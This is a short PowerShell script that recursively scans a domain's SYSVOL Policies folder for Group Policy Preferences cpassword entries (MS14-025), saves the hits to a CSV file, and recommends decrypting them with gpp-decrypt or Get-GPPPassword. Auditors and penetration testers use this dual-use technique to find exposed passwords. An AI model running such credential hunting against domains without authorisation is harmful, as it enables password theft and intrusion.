# Hunts SYSVOL for Group Policy Preferences cpassword blobs (MS14-025).
# These are AES-encrypted with a long-published Microsoft key - decrypt any
# hit with `gpp-decrypt` (Kali) or Get-GPPPassword once you have a candidate.
param([string]$DomainFQDN = $env:USERDNSDOMAIN)

$sysvol = "\\$DomainFQDN\SYSVOL\$DomainFQDN\Policies"

Get-ChildItem -Path $sysvol -Recurse -Include *.xml -ErrorAction SilentlyContinue |
    Select-String -Pattern 'cpassword="[^"]+"' |
    Select-Object Path, LineNumber, Line |
    Export-Csv -NoTypeInformation -Path "$pwd\gpp-cpassword-hits.csv"

Write-Host "Checked $sysvol - see gpp-cpassword-hits.csv for any cpassword hits."
